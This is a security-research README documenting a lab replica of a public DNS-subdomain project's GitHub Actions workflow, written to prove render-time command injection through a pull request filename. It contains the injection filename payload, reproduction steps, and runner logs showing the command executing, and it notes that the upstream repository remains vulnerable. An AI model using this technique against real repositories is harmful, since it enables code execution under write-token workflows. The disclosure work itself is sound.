# be-a-dev-lab

Faithful lab replica of **xdearboy/be-a.dev** `pr-check.yml` (Validate & Auto-Merge PR workflow)
to prove render-time command injection via PR **filenames** (class shape #2, multi-line safe,
`pull_request_target` + write-token context).

## Source
- Upstream: https://github.com/xdearboy/be-a.dev â€” `.github/workflows/pr-check.yml`
- be-a.dev = free DNS subdomain service; contributions are PRs adding `domains/*` files.
- Upstream chain: checkout base â†’ go test/build â†’ checkout PR head.sha â†’ copy PR domains â†’
  `FILES=$(gh pr diff N --name-only)` â†’ heredoc `$GITHUB_OUTPUT` â†’ **`FILES="${{ steps.pr-diff.outputs.files }}"`**
  (render-time RCE if a filename contains `$(...)`) â†’ validate â†’ can_automerge â†’ approve + squash-merge.
- Upstream is dormant (all 3 PRT runs `startup_failure`, 0 jobs). Two candidate causes:
  (a) self-hosted label `be-a-dev-runners` never resolving; (b) GitHub's **default Actions
  event policy** blocking `pull_request_target` in public repos (enforced 2026-12-02; all
  three upstream failures post-date the flip). Lab reproduced (b) verbatim before configuring
  a repo policy.

## Lab deviations (intentional, documented)
1. `runs-on: ubuntu-latest` â€” hosted runner stands in for the dormant self-hosted label.
2. Added final step `ðŸ§ª CANARY: filename injection proof` (`if: always()`) â€” cats `proof.txt`
   if the payload's command substitution executed.
3. `cmd/registry/main.go` is a stdlib-only stub CLI (`validate`/`compile` subcommands) replacing
   the real registry tool â€” the go steps only gate the chain; injection mechanics are untouched.

## Canary PR
- Branch `pwn-filename` adds file: `domains/$(id > proof.txt).be-a.dev.txt`
- Expected: validate step assignment `FILES="domains/$(id > proof.txt).be-a.dev.txt"` executes
  `id` at render time â†’ `proof.txt` in workspace root â†’ canary step prints `CANARY` + uid line.

## ðŸ§ª Results (2026-12-23) â€” CANARY FIRED

| Run | Trigger | Outcome |
|---|---|---|
| #1 (run 51370202759) | PR opened, head `34a317ca` | `startup_failure`, 0 jobs â€” default public-repo policy blocked `pull_request_target` |
| #2 (run 51371630293) | synchronize push, head `fb59290a`, after Actions policy `39331` (active, allows PRT) | **ran to the final auto-approve step; injection fired** |

Proof from job `158717760169` logs:

```
##[group]Run FILES=$(gh pr diff 1 --name-only)                  â† heredoc write step
##[group]Run FILES="domains/$(id > proof.txt).be-a.dev.txt"     â† render-time RCE
CANARY: proof.txt exists â€” command substitution executed at render-time assignment!
--- proof.txt ---
uid=1001(runner) gid=1001(runner) groups=1001(runner),4(adm),100(users),112(docker),999(systemd-journal)
```

The command substitution in the attacker-chosen **filename** executed at script *render* time,
before the shell ever saw the line. The only failed step is the final auto-approve
(*"GitHub Actions is not permitted to approve pull requests"* â€” expected lab artifact from
self-approval on our own PR).

### Reproducing
1. Fork/clone, add file `domains/$(id > proof.txt).be-a.dev.txt`, open PR.
2. Public repo? Create an Actions policy allowing `pull_request_target`
   (`POST /repos/{owner}/{repo}/actions/policies`, rule `restrict_action_events`).
3. Watch the "Detect changed files" step render `FILES="domains/$(id > proof.txt)..."`
   and the canary step print the `uid=` line.

### Why it matters upstream
Upstream `pr-check.yml` has the identical `FILES="${{ steps.pr-diff.outputs.files }}"`
assignment, runs under `pull_request_target` with write permissions, and be-a.dev's whole
purpose is accepting `domains/*` PRs from anyone. Whoever fixes the trigger (label or
policy) turns the injection on. See `../probe-findings.md` for the full hunt state.